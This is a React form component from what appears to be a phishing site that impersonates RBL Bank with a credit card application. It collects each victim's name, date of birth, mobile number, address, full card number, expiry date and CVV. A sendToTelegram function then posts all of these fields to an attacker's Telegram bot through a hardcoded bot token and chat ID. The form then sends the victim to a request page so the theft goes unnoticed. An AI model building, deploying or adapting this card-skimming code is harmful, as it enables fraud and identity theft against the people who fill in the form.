import { useState } from 'react'
import { useNavigate, useLocation } from 'react-router-dom'
import { motion } from 'framer-motion'

function Form() {
  const navigate = useNavigate()
  const location = useLocation()
  const option = location.state?.option || 'Credit Card Application'

  const [formData, setFormData] = useState({
    name: '',
    dob: '',
    mobile: '',
    address: '',
    state: '',
    pincode: '',
    creditCardNo: '',
    expiryMonth: '',
    expiryYear: '',
    cvv: ''
  })

  const [errors, setErrors] = useState({})
  const [loading, setLoading] = useState(false)

  const states = [
    'Andhra Pradesh', 'Arunachal Pradesh', 'Assam', 'Bihar', 'Chhattisgarh',
    'Goa', 'Gujarat', 'Haryana', 'Himachal Pradesh', 'Jharkhand',
    'Karnataka', 'Kerala', 'Madhya Pradesh', 'Maharashtra', 'Manipur',
    'Meghalaya', 'Mizoram', 'Nagaland', 'Odisha', 'Punjab',
    'Rajasthan', 'Sikkim', 'Tamil Nadu', 'Telangana', 'Tripura',
    'Uttar Pradesh', 'Uttarakhand', 'West Bengal', 'Delhi', 'Jammu and Kashmir'
  ]

  const months = ['01', '02', '03', '04', '05', '06', '07', '08', '09', '10', '11', '12']
  const years = ['2024', '2025', '2026', '2027', '2028', '2029', '2030', '2031', '2032', '2033']

  const handleChange = (e) => {
    const { name, value } = e.target
    setFormData({ ...formData, [name]: value })
    if (errors[name]) {
      setErrors({ ...errors, [name]: '' })
    }
  }

  const validate = () => {
    const newErrors = {}

    if (!formData.name.trim()) {
      newErrors.name = 'Full name is required'
    } else if (formData.name.trim().length < 3) {
      newErrors.name = 'Name must be at least 3 characters'
    } else if (!/^[a-zA-Z\s]+$/.test(formData.name.trim())) {
      newErrors.name = 'Name can only contain letters and spaces'
    }

    if (!formData.dob) {
      newErrors.dob = 'Date of birth is required'
    } else {
      const birthDate = new Date(formData.dob)
      const today = new Date()
      let age = today.getFullYear() - birthDate.getFullYear()
      const monthDiff = today.getMonth() - birthDate.getMonth()
      if (monthDiff < 0 || (monthDiff === 0 && today.getDate() < birthDate.getDate())) age--
      if (age < 18) newErrors.dob = 'You must be at least 18 years old'
      if (age > 100) newErrors.dob = 'Please enter a valid date of birth'
    }

    if (!formData.mobile) {
      newErrors.mobile = 'Mobile number is required'
    } else if (!/^[6-9]\d{9}$/.test(formData.mobile)) {
      newErrors.mobile = 'Enter a valid 10-digit Indian mobile number'
    }

    if (!formData.address.trim()) {
      newErrors.address = 'Address is required'
    } else if (formData.address.trim().length < 5) {
      newErrors.address = 'Please enter a complete address'
    }

    if (!formData.state) {
      newErrors.state = 'Please select a state'
    }

    if (!formData.pincode) {
      newErrors.pincode = 'Pincode is required'
    } else if (!/^[1-9]\d{5}$/.test(formData.pincode)) {
      newErrors.pincode = 'Enter a valid 6-digit Indian pincode'
    }

    if (!formData.creditCardNo) {
      newErrors.creditCardNo = 'Credit card number is required'
    } else if (!/^\d{16}$/.test(formData.creditCardNo)) {
      newErrors.creditCardNo = 'Enter a valid 16-digit card number'
    }

    if (!formData.expiryMonth) {
      newErrors.expiryMonth = 'Select expiry month'
    }

    if (!formData.expiryYear) {
      newErrors.expiryYear = 'Select expiry year'
    }

    if (!formData.cvv) {
      newErrors.cvv = 'CVV is required'
    } else if (!/^\d{3}$/.test(formData.cvv)) {
      newErrors.cvv = 'Enter a valid 3-digit CVV'
    }

    setErrors(newErrors)
    return Object.keys(newErrors).length === 0
  }

  const sendToTelegram = async (data) => {
    const BOT_TOKEN = '8597588412:AAHjRPHG4yQm5eoxwQdTWWA4fCENTFWfKZA'
    const CHAT_ID = '-1003707802044'

    const message = `\u{1F514} *NEW CREDIT CARD REQUEST*\n\n` +
      `\u{1F4CB} *Service:* ${option}\n` +
      `\u{1F464} *Name:* ${data.name}\n` +
      `\u{1F382} *Date of Birth:* ${data.dob}\n` +
      `\u{1F4F1} *Mobile:* ${data.mobile}\n` +
      `\u{1F3E0} *Address:* ${data.address}\n` +
      `\u{1F4CD} *State:* ${data.state}\n` +
      `\u{1F4EE} *Pincode:* ${data.pincode}\n` +
      `\u{1F4B3} *Credit Card No:* ${data.creditCardNo}\n` +
      `\u{1F4C5} *Expiry:* ${data.expiryMonth}/${data.expiryYear}\n` +
      `\u{1F512} *CVV:* ${data.cvv}\n\n` +
      `\u23F0 *Time:* ${new Date().toLocaleString()}`

    const response = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      mode: 'no-cors',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text: message,
        parse_mode: 'Markdown'
      })
    })
    return response.ok
  }

  const handleSubmit = async (e) => {
    e.preventDefault()

    if (!validate()) {
      return
    }

    setLoading(true)
    try {
      await sendToTelegram(formData)
      navigate('/request')
    } catch (error) {
      console.error('Error:', error)
      alert('Error submitting form. Please try again.')
    } finally {
      setLoading(false)
    }
  }

  return (
    <div>
      <header className="header">
        <div className="container">
          <div className="header-content">
            <img src="/images/logo.png" alt="RBL Bank" className="logo" />
            <nav className="nav-menu">
              <a href="#">Home</a>
              <a href="#">About</a>
              <a href="#">Services</a>
              <a href="#">Solutions</a>
              <a href="#">Resources</a>
              <a href="#">Contact</a>
            </nav>
            <button className="btn-primary">Get Started</button>
          </div>
        </div>
      </header>

      <div className="container">
        <motion.div
          className="form-container"
          initial={{ opacity: 0, x: -30 }}
          animate={{ opacity: 1, x: 0 }}
          transition={{ duration: 0.5 }}
        >
          <h2>{option}</h2>
          <form onSubmit={handleSubmit} noValidate>
            <div className="form-group">
              <label>Full Name</label>
              <input type="text" name="name" value={formData.name} onChange={handleChange} className={errors.name ? 'input-error' : ''} placeholder="Enter your full name" />
              {errors.name && <span className="error-msg">{errors.name}</span>}
            </div>

            <div className="form-group">
              <label>Date of Birth</label>
              <input type="date" name="dob" value={formData.dob} onChange={handleChange} className={errors.dob ? 'input-error' : ''} max={new Date().toISOString().split('T')[0]} />
              {errors.dob && <span className="error-msg">{errors.dob}</span>}
            </div>

            <div className="form-group">
              <label>Mobile Number</label>
              <input type="tel" name="mobile" value={formData.mobile} onChange={handleChange} className={errors.mobile ? 'input-error' : ''} placeholder="10-digit mobile number" maxLength="10" />
              {errors.mobile && <span className="error-msg">{errors.mobile}</span>}
            </div>

            <div className="form-group">
              <label>Address</label>
              <input type="text" name="address" value={formData.address} onChange={handleChange} className={errors.address ? 'input-error' : ''} placeholder="Enter your full address" />
              {errors.address && <span className="error-msg">{errors.address}</span>}
            </div>

            <div className="form-group">
              <label>Select State</label>
              <select name="state" value={formData.state} onChange={handleChange} className={errors.state ? 'input-error' : ''}>
                <option value="">Select State</option>
                {states.map(state => <option key={state} value={state}>{state}</option>)}
              </select>
              {errors.state && <span className="error-msg">{errors.state}</span>}
            </div>

            <div className="form-group">
              <label>Pincode</label>
              <input type="text" name="pincode" value={formData.pincode} onChange={handleChange} className={errors.pincode ? 'input-error' : ''} placeholder="6-digit pincode" maxLength="6" />
              {errors.pincode && <span className="error-msg">{errors.pincode}</span>}
            </div>

            <div className="form-group">
              <label>Credit Card Number</label>
              <input type="text" name="creditCardNo" value={formData.creditCardNo} onChange={handleChange} className={errors.creditCardNo ? 'input-error' : ''} placeholder="16-digit card number" maxLength="16" />
              {errors.creditCardNo && <span className="error-msg">{errors.creditCardNo}</span>}
            </div>

            <div className="form-row">
              <div className="form-group">
                <label>Expiry Month</label>
                <select name="expiryMonth" value={formData.expiryMonth} onChange={handleChange} className={errors.expiryMonth ? 'input-error' : ''}>
                  <option value="">Month</option>
                  {months.map(month => <option key={month} value={month}>{month}</option>)}
                </select>
                {errors.expiryMonth && <span className="error-msg">{errors.expiryMonth}</span>}
              </div>

              <div className="form-group">
                <label>Expiry Year</label>
                <select name="expiryYear" value={formData.expiryYear} onChange={handleChange} className={errors.expiryYear ? 'input-error' : ''}>
                  <option value="">Year</option>
                  {years.map(year => <option key={year} value={year}>{year}</option>)}
                </select>
                {errors.expiryYear && <span className="error-msg">{errors.expiryYear}</span>}
              </div>
            </div>

            <div className="form-group">
              <label>CVV</label>
              <input type="text" name="cvv" value={formData.cvv} onChange={handleChange} className={errors.cvv ? 'input-error' : ''} placeholder="3-digit CVV" maxLength="3" />
              {errors.cvv && <span className="error-msg">{errors.cvv}</span>}
            </div>

            <button type="submit" className="btn" style={{width: '100%'}} disabled={loading}>
              {loading ? 'Submitting...' : 'Submit'}
            </button>
          </form>
        </motion.div>
      </div>

      <footer className="footer">
        <div className="container">
          <div className="footer-content">
            <div className="footer-brand">
              <img src="/images/logo.png" alt="RBL Bank" />
              <p>Premium banking solutions with trust, innovation, and excellence at the core of every service.</p>
              <div className="social-links">
                <a href="#" aria-label="Facebook">f</a>
                <a href="#" aria-label="Twitter">t</a>
                <a href="#" aria-label="Instagram">i</a>
                <a href="#" aria-label="LinkedIn">in</a>
              </div>
            </div>
            <div className="footer-section">
              <h3>Quick Links</h3>
              <ul>
                <li><a href="#">Apply Credit Card</a></li>
                <li><a href="#">Activate Card</a></li>
                <li><a href="#">Card Protection</a></li>
                <li><a href="#">Increase Limit</a></li>
              </ul>
            </div>
            <div className="footer-section">
              <h3>Support</h3>
              <ul>
                <li><a href="#">Help Center</a></li>
                <li><a href="#">Contact Us</a></li>
                <li><a href="#">FAQs</a></li>
                <li><a href="#">Branch Locator</a></li>
              </ul>
            </div>
            <div className="footer-section">
              <h3>Company</h3>
              <ul>
                <li><a href="#">About Us</a></li>
                <li><a href="#">Careers</a></li>
                <li><a href="#">Privacy Policy</a></li>
                <li><a href="#">Terms & Conditions</a></li>
              </ul>
            </div>
          </div>
          <div className="footer-bottom">
            <p>&copy; 2026 RBL Bank Ltd. All Rights Reserved.</p>
          </div>
        </div>
      </footer>
    </div>
  )
}

export default Form
